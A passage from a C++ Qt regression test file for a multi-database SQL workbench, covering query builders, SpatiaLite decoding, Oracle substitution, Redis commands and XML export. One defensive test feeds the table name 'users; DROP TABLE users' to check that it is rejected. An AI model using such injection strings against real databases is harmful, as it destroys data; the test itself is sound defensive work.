        ptBlob.append(char(0xFE));

        const auto pt = quesail::decodeSpatiaLiteBlobGeometry(ptBlob);
        QVERIFY(pt.valid);
        QCOMPARE(pt.srid, 4326);
        QCOMPARE(pt.geometryType, QStringLiteral("POINT"));
        QCOMPARE(pt.minX, 12.5);
        QCOMPARE(pt.minY, 34.25);
        QCOMPARE(pt.wktPreview, QStringLiteral("SRID=4326; POINT (12.5 34.25)"));
    }

    {
        auto appendU32 = [](QByteArray& out, quint32 v, bool le) {
            const quint32 enc = le ? qToLittleEndian(v) : qToBigEndian(v);
            out.append(reinterpret_cast<const char*>(&enc), sizeof(enc));
        };
        auto appendF64 = [](QByteArray& out, double d, bool le) {
            quint64 raw = 0;
            std::memcpy(&raw, &d, sizeof(raw));
            raw = le ? qToLittleEndian(raw) : qToBigEndian(raw);
            out.append(reinterpret_cast<const char*>(&raw), sizeof(raw));
        };

        QByteArray polyBlob;
        polyBlob.append(char(0x00));
        polyBlob.append(char(0x00)); // Big endian
        appendU32(polyBlob, 3857, false);
        appendF64(polyBlob, 1.0, false);
        appendF64(polyBlob, 2.0, false);
        appendF64(polyBlob, 3.0, false);
        appendF64(polyBlob, 4.0, false);
        polyBlob.append(char(0x7C));
        appendU32(polyBlob, 3, false); // POLYGON
        appendU32(polyBlob, 1, false); // ring count payload
        polyBlob.append(char(0xFE));

        const auto poly = quesail::decodeSpatiaLiteBlobGeometry(polyBlob);
        QVERIFY(poly.valid);
        QCOMPARE(poly.srid, 3857);
        QCOMPARE(poly.geometryType, QStringLiteral("POLYGON"));
        QCOMPARE(poly.wktPreview, QStringLiteral("SRID=3857; POLYGON [BBOX(1 2, 3 4)]"));
    }

    // AT3: Dialect-aware quick table query shortcuts
    {
        QCOMPARE(quesail::buildTableQuickQuerySql(
                     quesail::DatabaseKind::PostgreSQL,
                     QStringLiteral("store.subscription_event_types"),
                     quesail::TableQuickQueryKind::SelectTopRows, 100),
                 QStringLiteral("SELECT * FROM \"store\".\"subscription_event_types\" LIMIT 100;"));
        QCOMPARE(quesail::buildTableQuickQuerySql(
                     quesail::DatabaseKind::SQLServer,
                     QStringLiteral("dbo.Orders"),
                     quesail::TableQuickQueryKind::SelectTopRows, 50),
                 QStringLiteral("SELECT TOP (50) * FROM [dbo].[Orders];"));
        QCOMPARE(quesail::buildTableQuickQuerySql(
                     quesail::DatabaseKind::Oracle,
                     QStringLiteral("HR.EMPLOYEES"),
                     quesail::TableQuickQueryKind::SelectTopRows, 25),
                 QStringLiteral("SELECT * FROM \"HR\".\"EMPLOYEES\" FETCH FIRST 25 ROWS ONLY;"));
        QCOMPARE(quesail::buildTableQuickQuerySql(
                     quesail::DatabaseKind::MySQL,
                     QStringLiteral("orders"),
                     quesail::TableQuickQueryKind::CountRows),
                 QStringLiteral("SELECT COUNT(*) AS row_count FROM `orders`;"));
    }

    // AT4: Oracle SQL*Plus &var / &&var substitution inside quotes and with trailing dot
    {
        const QString sql = QStringLiteral(
            "-- &commented_var\n"
            "SELECT * FROM &prefix._orders WHERE employee = '&Employee_name' AND dept = &&dept_id;");
        const auto scan = quesail::extractOracleSubstitutionVariables(sql);
        QVERIFY(!scan.defineDisabled);
        QCOMPARE(scan.variableNames,
                 (QStringList{QStringLiteral("prefix"), QStringLiteral("Employee_name"), QStringLiteral("dept_id")}));

        const QHash<QString, QString> vals{
            {QStringLiteral("prefix"), QStringLiteral("sales")},
            {QStringLiteral("employee_name"), QStringLiteral("Alice")},
            {QStringLiteral("dept_id"), QStringLiteral("42")},
        };
        const QString expanded = quesail::expandOracleSubstitutionVariables(sql, vals);
        QVERIFY(expanded.contains(QStringLiteral("-- &commented_var")));
        QVERIFY(expanded.contains(QStringLiteral("FROM sales_orders")));
        QVERIFY(expanded.contains(QStringLiteral("WHERE employee = 'Alice'")));
        QVERIFY(expanded.contains(QStringLiteral("AND dept = 42;")));
    }

    // AT5: Newline auto-indentation configuration helper
    {
        QCOMPARE(computeNextLineIndentation(QStringLiteral("    SELECT 1"), true, false), QStringLiteral("    "));
        QCOMPARE(computeNextLineIndentation(QStringLiteral("    "), true, false), QString());
        QCOMPARE(computeNextLineIndentation(QStringLiteral("    "), true, true), QStringLiteral("    "));
        QCOMPARE(computeNextLineIndentation(QStringLiteral("    SELECT 1"), false, false), QString());
    }

    // AT6: Per-database separate connection requirement & Azure SQL 40508 detection
    {
        QVERIFY(quesail::requiresSeparateConnectionPerDatabase(quesail::DatabaseKind::PostgreSQL));
        QVERIFY(quesail::requiresSeparateConnectionPerDatabase(
            quesail::DatabaseKind::SQLServer, QStringLiteral("contoso.database.windows.net")));
        QVERIFY(quesail::requiresSeparateConnectionPerDatabase(
            quesail::DatabaseKind::SQLServer, QStringLiteral("contoso.database.chinacloudapi.cn")));
        QVERIFY(!quesail::requiresSeparateConnectionPerDatabase(
            quesail::DatabaseKind::SQLServer, QStringLiteral("10.0.0.15")));
        QVERIFY(!quesail::requiresSeparateConnectionPerDatabase(quesail::DatabaseKind::MySQL));
        QVERIFY(quesail::isAzureSqlUseDatabaseUnsupportedError(
            QStringLiteral("Msg 40508, Level 16: USE statement is not supported to switch between databases.")));
    }
}

void WorkbenchRegressionTest::testSprintATBugFixesAndRegressions() {
    // Regression AT1: Existing top-level LIMIT, inner CTE LIMIT, and DML/multi-statement handling
    {
        const auto alreadyLimited = quesail::applyClickHouseFetchLimit(
            QStringLiteral("SELECT * FROM t LIMIT 10"), 200);
        QVERIFY(!alreadyLimited.limitApplied);
        QCOMPARE(alreadyLimited.sql, QStringLiteral("SELECT * FROM t LIMIT 10"));

        const auto innerCteLimit = quesail::applyClickHouseFetchLimit(
            QStringLiteral("WITH c AS (SELECT * FROM t LIMIT 5) SELECT * FROM c"), 200);
        QVERIFY(innerCteLimit.limitApplied);
        QCOMPARE(innerCteLimit.sql,
                 QStringLiteral("WITH c AS (SELECT * FROM t LIMIT 5) SELECT * FROM c LIMIT 200"));

        const auto insertStmt = quesail::applyClickHouseFetchLimit(
            QStringLiteral("INSERT INTO t VALUES (1)"), 200);
        QVERIFY(!insertStmt.limitApplied);
    }

    // Regression AT2: Truncated or corrupted SpatiaLite BLOBs fail safely
    {
        QVERIFY(!quesail::decodeSpatiaLiteBlobGeometry(QByteArray(10, '\x00')).valid);
        QByteArray badEnd(50, '\x01');
        badEnd[0] = char(0x00);
        badEnd[38] = char(0x7C);
        badEnd[49] = char(0xFF); // wrong terminator (not 0xFE)
        QVERIFY(!quesail::decodeSpatiaLiteBlobGeometry(badEnd).valid);
    }

    // Regression AT3: Table quick query rejects injection / excessive segments
    {
        QVERIFY(quesail::buildTableQuickQuerySql(
                    quesail::DatabaseKind::PostgreSQL, QStringLiteral("users; DROP TABLE users"))
                    .isEmpty());
        QVERIFY(quesail::buildTableQuickQuerySql(
                    quesail::DatabaseKind::PostgreSQL, QStringLiteral("a.b.c.d"))
                    .isEmpty());
        QVERIFY(quesail::buildTableQuickQuerySql(
                    quesail::DatabaseKind::SQLServer, QStringLiteral("[dbo"))
                    .isEmpty());
    }

    // Regression AT4: SET DEFINE OFF disables scanning/expansion; unknown vars remain literal
    {
        const QString disabled = QStringLiteral("SET DEFINE OFF;\nSELECT '&literal_ok' FROM dual;");
        const auto scan = quesail::extractOracleSubstitutionVariables(disabled);
        QVERIFY(scan.defineDisabled);
        QVERIFY(scan.variableNames.isEmpty());
        QCOMPARE(quesail::expandOracleSubstitutionVariables(disabled, {{QStringLiteral("literal_ok"), QStringLiteral("X")}}),
                 disabled);

        const QString kept = quesail::expandOracleSubstitutionVariables(
            QStringLiteral("SELECT '&unknown_var' FROM dual"), {{QStringLiteral("other"), QStringLiteral("1")}});
        QCOMPARE(kept, QStringLiteral("SELECT '&unknown_var' FROM dual"));
    }
}

void WorkbenchRegressionTest::testSprintAUFeatures() {
    // AU1: Bounded text preview disables word wrap on ultra-long lines and truncates > maxPreviewChars safely
    {
        const QString shortText = QStringLiteral("line 1\nline 2");
        const auto normalPlan = quesail::ui::CellInspectorDrawer::prepareBoundedTextPreview(shortText, true);
        QVERIFY(!normalPlan.disableWordWrap);
        QVERIFY(!normalPlan.truncated);
        QCOMPARE(normalPlan.displayText, shortText);

        const QString oneLongLine(10000, QLatin1Char('X'));
        const auto longLinePlan = quesail::ui::CellInspectorDrawer::prepareBoundedTextPreview(
            oneLongLine, true, 256 * 1024, 4096);
        QVERIFY(longLinePlan.disableWordWrap);
        QVERIFY(!longLinePlan.truncated);
        QCOMPARE(longLinePlan.displayText, oneLongLine);

        const QString hugeText(300 * 1024, QLatin1Char('Y'));
        const auto hugePlan = quesail::ui::CellInspectorDrawer::prepareBoundedTextPreview(
            hugeText, true, 256 * 1024, 4096);
        QVERIFY(hugePlan.disableWordWrap);
        QVERIFY(hugePlan.truncated);
        QCOMPARE(hugePlan.originalChars, 300 * 1024);
        QVERIFY(hugePlan.displayText.contains(QStringLiteral("预览已截断")));
    }

    // AU2: PostgreSQL partition-excluding & bounded table catalog SQL
    {
        quesail::PostgresTableListOptions opts;
        opts.excludeChildPartitions = true;
        opts.maxTables = 1000;
        opts.nameFilter = QStringLiteral("orders");
        const QString sql = quesail::buildPostgresTablesCatalogSql(QStringLiteral("public"), opts);
        QVERIFY(sql.contains(QStringLiteral("n.nspname = 'public'")));
        QVERIFY(sql.contains(QStringLiteral("NOT c.relispartition")));
        QVERIFY(sql.contains(QStringLiteral("c.relname ILIKE '%orders%' ESCAPE '\\'")));
        QVERIFY(sql.contains(QStringLiteral("LIMIT 1000;")));

        opts.excludeChildPartitions = false;
        opts.includeForeignTables = false;
        const QString allSql = quesail::buildPostgresTablesCatalogSql(QStringLiteral("sales"), opts);
        QVERIFY(!allSql.contains(QStringLiteral("relispartition")));
        QVERIFY(allSql.contains(QStringLiteral("c.relkind IN ('r', 'p')")));
    }

    // AU3: User-defined SQL macro template expansion
    {
        quesail::SqlMacroContext ctx;
        ctx.selection = QStringLiteral("orders");
        ctx.database = QStringLiteral("app_db");
        ctx.schema = QStringLiteral("public");
        ctx.table = QStringLiteral("users");
        QString err;
        QCOMPARE(quesail::expandSqlMacroTemplate(
                     QStringLiteral("SELECT * FROM ${selection} LIMIT 1000;"), ctx, &err),
                 QStringLiteral("SELECT * FROM orders LIMIT 1000;"));
        QVERIFY(err.isEmpty());
        QCOMPARE(quesail::expandSqlMacroTemplate(
                     QStringLiteral("SELECT * FROM $SELECTION$ -- ${database}.${schema}.${table}"), ctx, &err),
                 QStringLiteral("SELECT * FROM orders -- app_db.public.users"));
    }

    // AU4: External script reload decision policy
    {
        const QByteArray h1("abc123");
        const QByteArray h2("def456");
        QCOMPARE(quesail::decideExternalScriptReload(true, false, h1, h1, true),
                 quesail::ExternalReloadAction::NoChange);
        QCOMPARE(quesail::decideExternalScriptReload(true, false, h1, h2, true),
                 quesail::ExternalReloadAction::AutoReload);
        QCOMPARE(quesail::decideExternalScriptReload(false, false, h1, h2, true),
                 quesail::ExternalReloadAction::PromptConflict);
        QCOMPARE(quesail::decideExternalScriptReload(true, false, h1, h2, false),
                 quesail::ExternalReloadAction::FileRemoved);
    }

    // AU5: Oracle column-name metadata search SQL (11g ROWNUM compatible)
    {
        const QString userSql = quesail::buildOracleColumnMetadataSearchSql(QStringLiteral("tenant_id"));
        QVERIFY(userSql.contains(QStringLiteral("FROM USER_TAB_COLUMNS")));
        QVERIFY(userSql.contains(QStringLiteral("UPPER('%" "tenant\\_id%') ESCAPE '\\'")));
        QVERIFY(userSql.contains(QStringLiteral("WHERE ROWNUM <= 500")));

        const QString allSql = quesail::buildOracleColumnMetadataSearchSql(
            QStringLiteral("email"), QStringLiteral("hr"), false, 200);
        QVERIFY(allSql.contains(QStringLiteral("FROM ALL_TAB_COLUMNS")));
        QVERIFY(allSql.contains(QStringLiteral("owner = UPPER('hr')")));
        QVERIFY(allSql.contains(QStringLiteral("WHERE ROWNUM <= 200")));
    }

    // AU6: formatSqlOnSave & autoReloadExternalScripts settings persistence
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString settingsPath = dir.filePath(QStringLiteral("settings.json"));
        ApplicationSettings src;
        src.formatSqlOnSave = true;
        src.autoReloadExternalScripts = true;
        saveApplicationSettings(settingsPath, src);

        const ApplicationSettings loaded = loadApplicationSettings(settingsPath);
        QVERIFY(loaded.formatSqlOnSave);
        QVERIFY(loaded.autoReloadExternalScripts);

        const QByteArray bundle = exportSanitizedSettingsBundle(src);
        ApplicationSettings dst;
        QString err;
        QVERIFY(importSanitizedSettingsBundle(bundle, dst, &err));
        QVERIFY(dst.formatSqlOnSave);
        QVERIFY(dst.autoReloadExternalScripts);
    }
}

void WorkbenchRegressionTest::testSprintAUBugFixesAndRegressions() {
    // Regression AU1: Non-wrap content modes (JSON/XML/Hex) always disable word wrap
    {
        const auto noWrapPlan = quesail::ui::CellInspectorDrawer::prepareBoundedTextPreview(
            QStringLiteral("{\"a\":1}"), false);
        QVERIFY(noWrapPlan.disableWordWrap);
        QVERIFY(!noWrapPlan.truncated);
    }

    // Regression AU2: Empty schema returns empty SQL; LIKE wildcards are escaped cleanly
    {
        QVERIFY(quesail::buildPostgresTablesCatalogSql(QString()).isEmpty());
        quesail::PostgresTableListOptions opts;
        opts.nameFilter = QStringLiteral("a_b%c");
        const QString sql = quesail::buildPostgresTablesCatalogSql(QStringLiteral("public"), opts);
        QVERIFY(sql.contains(QStringLiteral("ILIKE '%a\\_b\\%c%' ESCAPE '\\'")));
    }

    // Regression AU3: Missing placeholder error & non-recursive macro expansion
    {
        quesail::SqlMacroContext emptySel;
        emptySel.selection = QString();
        emptySel.table = QStringLiteral("users");
        QString err;
        QVERIFY(quesail::expandSqlMacroTemplate(QStringLiteral("SELECT * FROM ${selection}"), emptySel, &err).isEmpty());
        QVERIFY(!err.isEmpty());

        quesail::SqlMacroContext selfRef;
        selfRef.selection = QStringLiteral("${table}");
        selfRef.table = QStringLiteral("should_not_expand");
        QCOMPARE(quesail::expandSqlMacroTemplate(QStringLiteral("SELECT '${selection}'"), selfRef, &err),
                 QStringLiteral("SELECT '${table}'"));
    }

    // Regression AU4: Local unsaved edits NEVER trigger silent AutoReload even when enabled
    {
        const QByteArray h1("111");
        const QByteArray h2("222");
        QCOMPARE(quesail::decideExternalScriptReload(true, true, h1, h2, true),
                 quesail::ExternalReloadAction::PromptConflict);
    }

    // Regression AU5: Empty column pattern rejected; single quotes escaped
    {
        QVERIFY(quesail::buildOracleColumnMetadataSearchSql(QString()).isEmpty());
        const QString quoted = quesail::buildOracleColumnMetadataSearchSql(
            QStringLiteral("o'clock"), QStringLiteral("hr'1"));
        QVERIFY(quoted.contains(QStringLiteral("o''clock")));
        QVERIFY(quoted.contains(QStringLiteral("hr''1")));
    }
}

void WorkbenchRegressionTest::testSprintAVFeatures() {
    // AV1: SQL Server DROP COLUMN drops default constraint first
    {
        const QString dropDef = quesail::buildSqlServerDropDefaultConstraintSql(
            QStringLiteral("[dbo].[orders]"), QStringLiteral("status"));
        QVERIFY(dropDef.contains(QStringLiteral("sys.default_constraints")));
        QVERIFY(dropDef.contains(QStringLiteral("QUOTENAME(@df)")));

        quesail::ConnectionProfile mssql;
        mssql.driver = quesail::DatabaseKind::SQLServer;
        quesail::TableDefinition before;
        before.exists = true;
        before.node.schema = QStringLiteral("dbo");
        before.node.object = QStringLiteral("orders");
        quesail::TableColumn cId;
        cId.originalName = cId.name = QStringLiteral("id");
        cId.type = QStringLiteral("int");
        cId.nullable = false;
        cId.primaryKey = 1;
        quesail::TableColumn cStatus;
        cStatus.originalName = cStatus.name = QStringLiteral("status");
        cStatus.type = QStringLiteral("nvarchar(32)");
        cStatus.defaultExpression = QStringLiteral("(N'active')");
        before.columns = {cId, cStatus};

        quesail::TableDefinition after = before;
        after.columns = {cId};
        const QStringList stmts = quesail::tableChangeSql(mssql, before, after);
        QCOMPARE(stmts.size(), 2);
        QVERIFY(stmts.at(0).contains(QStringLiteral("sys.default_constraints")));
        QVERIFY(stmts.at(1).contains(QStringLiteral("ALTER TABLE [dbo].[orders] DROP COLUMN [status]")));
    }

    // AV2: Copy selected grid rows as SQL UPDATE
    {
        const QStringList cols{QStringLiteral("id"), QStringLiteral("name"), QStringLiteral("score")};
        const QStringList colTypes{QStringLiteral("bigint"), QStringLiteral("text"), QStringLiteral("integer")};
        const QVector<QVector<std::optional<QVariant>>> rows = {
            {QVariant::fromValue(1), QVariant(QStringLiteral("Alice")), QVariant::fromValue(95)},
            {std::nullopt, QVariant(QStringLiteral("Bob")), QVariant::fromValue(80)},
        };
        const QString sql = quesail::ui::formatGridRowsAsSqlUpdate(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("users"), cols, colTypes, rows,
            {QStringLiteral("id")});
        QVERIFY(sql.contains(QStringLiteral("UPDATE \"users\" SET \"name\" = 'Alice', \"score\" = 95 WHERE \"id\" = 1;")));
        QVERIFY(sql.contains(QStringLiteral("UPDATE \"users\" SET \"name\" = 'Bob', \"score\" = 80 WHERE \"id\" IS NULL;")));
    }

    // AV3: MongoDB modal editor preserves structured arrays/objects and valid $oid
    {
        const QString arrText = QStringLiteral("[{\"$oid\":\"507f1f77bcf86cd799439011\"},{\"tag\":\"vip\"}]");
        const auto parsed = quesail::parseMongoEditedCellValue(arrText, true);
        QVERIFY(parsed.valid);
        QVERIFY(parsed.isStructuredJson);
        QVERIFY(parsed.value.isArray());
        QCOMPARE(parsed.value.toArray().size(), 2);
        QCOMPARE(parsed.value.toArray().at(0).toObject().value(QStringLiteral("$oid")).toString(),
                 QStringLiteral("507f1f77bcf86cd799439011"));
    }

    // AV4: PostgreSQL ALTER SUBSCRIPTION splits REFRESH PUBLICATION out of transaction block
    {
        quesail::PostgresSubscriptionChanges ch;
        ch.subscriptionName = QStringLiteral("analytics_sub");
        ch.newOwner = QStringLiteral("repl_admin");
        ch.setPublications = {QStringLiteral("pub_orders")};
        ch.setOptions = {QStringLiteral("slot_name = 'analytics_slot'")};
        ch.refreshPublication = true;

        const auto plan = quesail::buildPostgresAlterSubscriptionPlan(ch);
        QVERIFY(plan.requiresAutocommitSplit);
        QCOMPARE(plan.transactionalStatements.size(), 3);
        QVERIFY(plan.transactionalStatements.at(0).contains(QStringLiteral("OWNER TO \"repl_admin\"")));
        QVERIFY(plan.transactionalStatements.at(1).contains(QStringLiteral("WITH (refresh = false)")));
        QCOMPARE(plan.autocommitStatements,
                 (QStringList{QStringLiteral("ALTER SUBSCRIPTION \"analytics_sub\" REFRESH PUBLICATION;")}));
    }

    // AV5: Batch DROP DATABASE skips protected system databases
    {
        const auto pgPlan = quesail::buildBatchDropDatabasesSql(
            quesail::DatabaseKind::PostgreSQL,
            {QStringLiteral("app_staging"), QStringLiteral("postgres"), QStringLiteral("template1"), QStringLiteral("qa_db")});
        QCOMPARE(pgPlan.dropStatements,
                 (QStringList{QStringLiteral("DROP DATABASE IF EXISTS \"app_staging\";"),
                              QStringLiteral("DROP DATABASE IF EXISTS \"qa_db\";")}));
        QCOMPARE(pgPlan.skippedSystemDatabases, (QStringList{QStringLiteral("postgres"), QStringLiteral("template1")}));
    }

    // AV6: Redis new-key command builder across types + TTL
    {
        quesail::RedisNewKeySpec sSpec;
        sSpec.key = QStringLiteral("session:101");
        sSpec.type = QStringLiteral("string");
        sSpec.value = QStringLiteral("active");
        sSpec.ttlSeconds = 60;
        const auto sPlan = quesail::buildRedisCreateKeyCommands(sSpec);
        QVERIFY(sPlan.valid);
        QCOMPARE(sPlan.commands.size(), 1);
        QCOMPARE(sPlan.commands.at(0),
                 (QStringList{QStringLiteral("SET"), QStringLiteral("session:101"),
                              QStringLiteral("active"), QStringLiteral("EX"), QStringLiteral("60")}));

        quesail::RedisNewKeySpec hSpec;
        hSpec.key = QStringLiteral("user:1");
        hSpec.type = QStringLiteral("hash");
        hSpec.field = QStringLiteral("role");
        hSpec.value = QStringLiteral("admin");
        hSpec.ttlSeconds = 120;
        const auto hPlan = quesail::buildRedisCreateKeyCommands(hSpec);
        QVERIFY(hPlan.valid);
        QCOMPARE(hPlan.commands.size(), 2);
        QCOMPARE(hPlan.commands.at(0),
                 (QStringList{QStringLiteral("HSET"), QStringLiteral("user:1"), QStringLiteral("role"), QStringLiteral("admin")}));
        QCOMPARE(hPlan.commands.at(1),
                 (QStringList{QStringLiteral("EXPIRE"), QStringLiteral("user:1"), QStringLiteral("120")}));
    }
}

void WorkbenchRegressionTest::testSprintAVBugFixesAndRegressions() {
    // Regression AV1: Dropping a SQL Server column without default constraint omits sys.default_constraints block
    {
        quesail::ConnectionProfile mssql;
        mssql.driver = quesail::DatabaseKind::SQLServer;
        quesail::TableDefinition before;
        before.exists = true;
        before.node.schema = QStringLiteral("dbo");
        before.node.object = QStringLiteral("orders");
        quesail::TableColumn cId, cNote;
        cId.originalName = cId.name = QStringLiteral("id");
        cId.type = QStringLiteral("int");
        cId.nullable = false;
        cId.primaryKey = 1;
        cNote.originalName = cNote.name = QStringLiteral("note");
        cNote.type = QStringLiteral("nvarchar(100)");
        before.columns = {cId, cNote};
        quesail::TableDefinition after = before;
        after.columns = {cId};
        const QStringList stmts = quesail::tableChangeSql(mssql, before, after);
        QCOMPARE(stmts, (QStringList{QStringLiteral("ALTER TABLE [dbo].[orders] DROP COLUMN [note]")}));
    }

    // Regression AV2: Empty selection returns empty; single column selection still builds valid UPDATE
    {
        QVERIFY(quesail::ui::formatGridRowsAsSqlUpdate(
                    quesail::DatabaseKind::MySQL, QStringLiteral("t"), {}, {}, {})
                    .isEmpty());
        const QString singleCol = quesail::ui::formatGridRowsAsSqlUpdate(
            quesail::DatabaseKind::MySQL, QStringLiteral("t"), {QStringLiteral("flag")},
            {QStringLiteral("int")}, {{QVariant::fromValue(1)}});
        QCOMPARE(singleCol, QStringLiteral("UPDATE `t` SET `flag` = 1 WHERE `flag` = 1;\n"));
    }

    // Regression AV3: Corrupted buffer ObjectId and malformed $oid are rejected
    {
        const auto bufErr = quesail::parseMongoEditedCellValue(
            QStringLiteral("[{\"buffer\":{\"0\":80,\"11\":17}}]"), true);
        QVERIFY(!bufErr.valid);
        QVERIFY(!bufErr.error.isEmpty());

        const auto oidErr = quesail::parseMongoEditedCellValue(
            QStringLiteral("{\"$oid\":\"not-hex\"}"), true);
        QVERIFY(!oidErr.valid);
    }

    // Regression AV4 & AV5: Refresh-only requires no split; batch drop deduplicates case-insensitively
    {
        quesail::PostgresSubscriptionChanges refreshOnly;
        refreshOnly.subscriptionName = QStringLiteral("sub_a");
        refreshOnly.refreshPublication = true;
        const auto plan = quesail::buildPostgresAlterSubscriptionPlan(refreshOnly);
        QVERIFY(!plan.requiresAutocommitSplit);
        QVERIFY(plan.transactionalStatements.isEmpty());
        QCOMPARE(plan.autocommitStatements.size(), 1);

        const auto dropDedup = quesail::buildBatchDropDatabasesSql(
            quesail::DatabaseKind::MySQL,
            {QStringLiteral("demo"), QStringLiteral("DEMO"), QStringLiteral("mysql"), QStringLiteral("sys")});
        QCOMPARE(dropDedup.dropStatements, (QStringList{QStringLiteral("DROP DATABASE IF EXISTS `demo`;")}));
        QCOMPARE(dropDedup.skippedSystemDatabases, (QStringList{QStringLiteral("mysql"), QStringLiteral("sys")}));
    }

    // Regression AV6: Empty Redis value rejected unless explicitly allowed; invalid hash/zset rejected
    {
        quesail::RedisNewKeySpec emptyVal;
        emptyVal.key = QStringLiteral("k1");
        emptyVal.type = QStringLiteral("string");
        emptyVal.value = QString();
        const auto rejected = quesail::buildRedisCreateKeyCommands(emptyVal);
        QVERIFY(!rejected.valid);
        QVERIFY(!rejected.error.isEmpty());

        emptyVal.allowEmptyValue = true;
        QVERIFY(quesail::buildRedisCreateKeyCommands(emptyVal).valid);

        quesail::RedisNewKeySpec badZset;
        badZset.key = QStringLiteral("z1");
        badZset.type = QStringLiteral("zset");
        badZset.value = QStringLiteral("m1");
        badZset.score = std::numeric_limits<double>::quiet_NaN();
        QVERIFY(!quesail::buildRedisCreateKeyCommands(badZset).valid);
    }
}

void WorkbenchRegressionTest::testSprintAWFeatures() {
    // AW1: Unique sanitized XML element names (ASCII + Unicode deduplication)
    {
        const QStringList asciiUnique = quesail::sanitizeUniqueXmlElementNames(
            {QStringLiteral("user name"), QStringLiteral("user/name"),
             QStringLiteral("姓名"), QStringLiteral("地址")},
            true);
        QCOMPARE(asciiUnique,
                 (QStringList{QStringLiteral("user_name"), QStringLiteral("user_name_2"),
                              QStringLiteral("column_3"), QStringLiteral("column_4")}));

        quesail::QueryResult res;
        res.columns = {QStringLiteral("a b"), QStringLiteral("a/b")};
        res.rows = {{QStringLiteral("x"), QStringLiteral("y")}};
        const QString xml = quesail::exportQueryResultAsXml(res);
        QVERIFY(xml.contains(QStringLiteral("<a_b>x</a_b>")));
        QVERIFY(xml.contains(QStringLiteral("<a_b_2>y</a_b_2>")));
    }

    // AW2: Redshift Serverless host detection & SYS_QUERY_HISTORY active queries SQL
    {
        QVERIFY(quesail::isRedshiftServerlessHost(
            QStringLiteral("workgroup.123456.us-east-1.redshift-serverless.amazonaws.com")));
        QVERIFY(!quesail::isRedshiftServerlessHost(
            QStringLiteral("cluster1.abc.us-east-1.redshift.amazonaws.com")));
        const QString serverlessSql = quesail::buildRedshiftActiveQueriesSql(true, 100);
        QVERIFY(serverlessSql.contains(QStringLiteral("FROM sys_query_history")));
        QVERIFY(serverlessSql.contains(QStringLiteral("LIMIT 100;")));
        const QString provSql = quesail::buildRedshiftActiveQueriesSql(false, 50);
        QVERIFY(provSql.contains(QStringLiteral("FROM stv_recents")));
    }

    // AW3: PostgreSQL WITH (...) storage options emitted even without autovacuum_enabled
    {
        const QString withClause = quesail::formatPostgresTableStorageOptionsClause({
            QStringLiteral("autovacuum_vacuum_threshold=100"),
            QStringLiteral("fillfactor=80"),
            QStringLiteral("toast.autovacuum_enabled=false"),
        });
        QCOMPARE(withClause,
                 QStringLiteral("WITH (autovacuum_vacuum_threshold = 100, fillfactor = 80, toast.autovacuum_enabled = false)"));
    }

    // AW4: PostgreSQL partitioned table row & size aggregation via pg_partition_tree
    {
        const QString statsSql = quesail::buildPostgresPartitionedTableStatsSql(
            QStringLiteral("analytics"), QStringLiteral("events"));
        QVERIFY(statsSql.contains(QStringLiteral("pg_catalog.pg_partition_tree(parent.oid)")));
        QVERIFY(statsSql.contains(QStringLiteral("GREATEST(child.reltuples, 0)")));
        QVERIFY(statsSql.contains(QStringLiteral("pg_catalog.pg_total_relation_size(child.oid)")));
        QVERIFY(statsSql.contains(QStringLiteral("n.nspname = 'analytics' AND parent.relname = 'events'")));
    }

    // AW5: MySQL 9.x native VECTOR(N) type validation
    {
        const auto vecExplicit = quesail::inspectMysqlVectorColumnType(QStringLiteral("VECTOR(1536)"), 9);
        QVERIFY(vecExplicit.isVectorType);
        QVERIFY(vecExplicit.valid);
        QCOMPARE(vecExplicit.dimensions, 1536);
        QCOMPARE(vecExplicit.normalizedType, QStringLiteral("VECTOR(1536)"));

        const auto vecDefault = quesail::inspectMysqlVectorColumnType(QStringLiteral("vector"), 9);
        QVERIFY(vecDefault.isVectorType);
        QVERIFY(vecDefault.valid);
        QCOMPARE(vecDefault.dimensions, 2048);
        QCOMPARE(vecDefault.normalizedType, QStringLiteral("VECTOR(2048)"));
    }

    // AW6a: Doris SHOW CREATE TABLE index extraction
    {
        const QString dorisDdl = QStringLiteral(
            "CREATE TABLE `logs` (\n"
            "  `id` BIGINT,\n"
            "  `msg` TEXT,\n"
            "  `uid` BIGINT,\n"
            "  INDEX idx_msg (`msg`) USING INVERTED PROPERTIES(\"parser\" = \"english\") COMMENT 'fulltext idx',\n"
            "  INDEX idx_uid (`uid`) USING BITMAP\n"
            ") ENGINE=OLAP;");
        const auto idxList = quesail::parseDorisShowCreateTableIndexes(dorisDdl);
        QCOMPARE(idxList.size(), 2);
        QCOMPARE(idxList.at(0).name, QStringLiteral("idx_msg"));
        QCOMPARE(idxList.at(0).columns, (QStringList{QStringLiteral("msg")}));
        QCOMPARE(idxList.at(0).indexType, QStringLiteral("INVERTED"));
        QCOMPARE(idxList.at(0).comment, QStringLiteral("fulltext idx"));
        QCOMPARE(idxList.at(1).name, QStringLiteral("idx_uid"));
        QCOMPARE(idxList.at(1).indexType, QStringLiteral("BITMAP"));
    }

    // AW6b: PostgreSQL COPY ... (mapped columns) FROM STDIN SQL builder
    {
        const QString copySql = quesail::buildPostgresCopyFromStdinSql(
            QStringLiteral("public"), QStringLiteral("orders"),
            {QStringLiteral("id"), QStringLiteral("amount")}, true, true, QLatin1Char(','));
        QCOMPARE(copySql,
                 QStringLiteral("COPY \"public\".\"orders\" (\"id\", \"amount\") FROM STDIN WITH (FORMAT csv, HEADER true, DELIMITER ',');"));
    }
}

void WorkbenchRegressionTest::testSprintAWBugFixesAndRegressions() {
    // Regression AW1: Leading xml/digit names stay valid XML & unique
    {
        const QStringList tags = quesail::sanitizeUniqueXmlElementNames(
            {QStringLiteral("xml_id"), QStringLiteral("xml id"), QStringLiteral("123")}, true);
        QCOMPARE(tags, (QStringList{QStringLiteral("_xml_id"), QStringLiteral("_xml_id_2"), QStringLiteral("_123")}));
    }

    // Regression AW3: Invalid reloptions keys ignored; duplicate keys overwrite cleanly
    {
        QVERIFY(quesail::formatPostgresTableStorageOptionsClause({QStringLiteral("bad key=1"), QStringLiteral("noequals")}).isEmpty());
        const QString deduped = quesail::formatPostgresTableStorageOptionsClause(
            {QStringLiteral("fillfactor=70"), QStringLiteral("fillfactor=90")});
        QCOMPARE(deduped, QStringLiteral("WITH (fillfactor = 90)"));
    }

    // Regression AW4: Empty PG schema/table returns empty; single quotes escaped
    {
        QVERIFY(quesail::buildPostgresPartitionedTableStatsSql(QString(), QStringLiteral("t")).isEmpty());
        const QString quoted = quesail::buildPostgresPartitionedTableStatsSql(
